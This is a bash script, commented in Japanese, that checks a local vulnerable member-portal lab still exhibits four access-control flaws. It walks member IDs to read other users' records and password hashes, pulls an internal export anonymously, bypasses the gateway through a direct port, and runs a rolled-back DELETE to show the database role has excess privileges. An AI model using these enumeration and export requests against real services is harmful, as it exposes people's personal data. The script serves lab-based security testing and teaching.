#!/usr/bin/env bash
# main（脆弱な構成）で、アクセス制御の不備4点が再現することを確かめる。
# 127.0.0.1 の手元のラボ以外には絶対に実行しないこと。
set -euo pipefail

cd "$(dirname "$0")/.."
if [[ ! -f docker-compose.yml ]]; then
  echo "ERROR: run this script from the lab's scripts/ directory (docker-compose.yml not found in $(pwd))" >&2
  exit 1
fi
PORT="${LAB_PORT:-18900}"
DIRECT_PORT="${LAB_DIRECT_PORT:-18901}"
BASE_URL="http://127.0.0.1:${PORT}"
SERVICE_ID="jusnity-member-portal-lab"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

echo "=== [0] Waiting for ${SERVICE_ID} on ${BASE_URL}/ready ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-member-portal-lab" and d.get("members_seeded")==6 else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: ${SERVICE_ID} did not become ready on ${BASE_URL} (another service on this port, or the lab is not running)" >&2
  exit 1
fi

pre_logs="$(docker compose exec -T db psql -U postgres -d member_portal -t -A -c "SELECT count(*) FROM access_audit_logs;")"
if ! [[ "$pre_logs" =~ ^[0-9]+$ ]]; then
  echo "ERROR: could not read access_audit_logs (got '${pre_logs}')" >&2
  exit 1
fi

echo "=== [1] Object-level: a logged-in member walks member numbers and reads other members' records ==="
for n in 100001 100002 100003 100004 100005 100006; do
  code="$(curl -s -o "$TMP_DIR/m_${n}.json" -w '%{http_code}' -m 5 -H "Authorization: Bearer tok_member_taro" "${BASE_URL}/api/members/${n}")"
  if [[ "$code" != "200" ]]; then
    echo "FAIL: expected 200 for member ${n} with tok_member_taro on vulnerable main, got ${code}" >&2
    exit 1
  fi
done
python3 - "$TMP_DIR" <<'PY'
import json, pathlib, sys
d = pathlib.Path(sys.argv[1])
names, hashes, withdrawn = [], 0, 0
for n in range(100001, 100007):
    obj = json.loads((d / f"m_{n}.json").read_text(encoding="utf-8"))
    if obj.get("member_no") != n:
        sys.exit(f"FAIL: member {n} body has member_no={obj.get('member_no')}")
    names.append(obj.get("full_name"))
    if str(obj.get("password_hash", "")).startswith("demo_hash_not_real_"):
        hashes += 1
    if obj.get("member_status") == "withdrawn":
        withdrawn += 1
others = [x for x in names if x != "山田 太郎"]
if len(set(others)) != 5 or "佐藤 花子" not in others or hashes != 6 or withdrawn != 1:
    sys.exit(f"FAIL: unexpected enumeration result names={names} hashes={hashes} withdrawn={withdrawn}")
print(f"REPRODUCED [1]: member 100001 read 5 other members' records (incl. 1 withdrawn) and 6 password hashes by changing the member number.")
PY

echo "=== [2] Exposure scope: the internal bulk export is reachable through the public gateway, and the direct backend port is open ==="
code="$(curl -s -o "$TMP_DIR/export_gw.json" -w '%{http_code}' -m 5 "${BASE_URL}/internal/member-export")"
if [[ "$code" != "200" ]]; then
  echo "FAIL: expected anonymous /internal/member-export via gateway to return 200 on vulnerable main, got ${code}" >&2
  exit 1
fi
python3 - "$TMP_DIR/export_gw.json" <<'PY'
import json, pathlib, sys
obj = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
items = obj.get("items") or []
if obj.get("count") != 6 or len(items) != 6 or not all("password_hash" in x and "email" in x for x in items):
    sys.exit(f"FAIL: unexpected export body count={obj.get('count')}")
print("REPRODUCED [2a]: anonymous request through the public gateway exported all 6 members with password hashes.")
PY
direct_resp="$(curl -fsS -m 3 "http://127.0.0.1:${DIRECT_PORT}/ready" || true)"
if ! printf '%s' "$direct_resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-member-portal-lab" else 1)' 2>/dev/null; then
  echo "FAIL: expected direct backend port ${DIRECT_PORT} to serve ${SERVICE_ID}" >&2
  exit 1
fi
echo "REPRODUCED [2b]: direct backend port ${DIRECT_PORT} bypasses the gateway."

echo "=== [3] Function-level: the export function does not check the caller's role (checked inside the api container) ==="
docker compose exec -T api python3 - <<'PY'
import sys, urllib.request, urllib.error

def get(token):
    req = urllib.request.Request("http://127.0.0.1:8000/internal/member-export")
    if token:
        req.add_header("Authorization", f"Bearer {token}")
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            return r.status
    except urllib.error.HTTPError as e:
        return e.code

for label, tok in (("anonymous", None), ("member", "tok_member_taro")):
    st = get(tok)
    if st != 200:
        sys.exit(f"FAIL: expected export to return 200 for {label} on vulnerable main, got {st}")
print("REPRODUCED [3]: export returned 200 to both an anonymous caller and an ordinary member (no role check).")
PY

docker compose exec -T api python3 - <<'PY'
import os, sys, psycopg
with psycopg.connect(os.environ["DATABASE_URL"], autocommit=True) as conn:
    try:
        conn.execute("BEGIN")
        conn.execute("DELETE FROM lab_members WHERE member_no = 100005")
        conn.execute("ROLLBACK")
    except psycopg.Error as exc:
        sys.exit(f"FAIL: expected app role to be able to DELETE lab_members on vulnerable main ({exc.sqlstate})")
print("REPRODUCED [3b]: the app DB role can DELETE member rows (rolled back).")
PY

echo "=== [4] Audit trail: none of the requests above were recorded ==="
post_logs="$(docker compose exec -T db psql -U postgres -d member_portal -t -A -c "SELECT count(*) FROM access_audit_logs;")"
if [[ "$post_logs" != "$pre_logs" ]]; then
  echo "FAIL: expected no new audit rows on vulnerable main (pre=${pre_logs}, post=${post_logs})" >&2
  exit 1
fi
echo "REPRODUCED [4]: new rows in access_audit_logs = 0."
echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
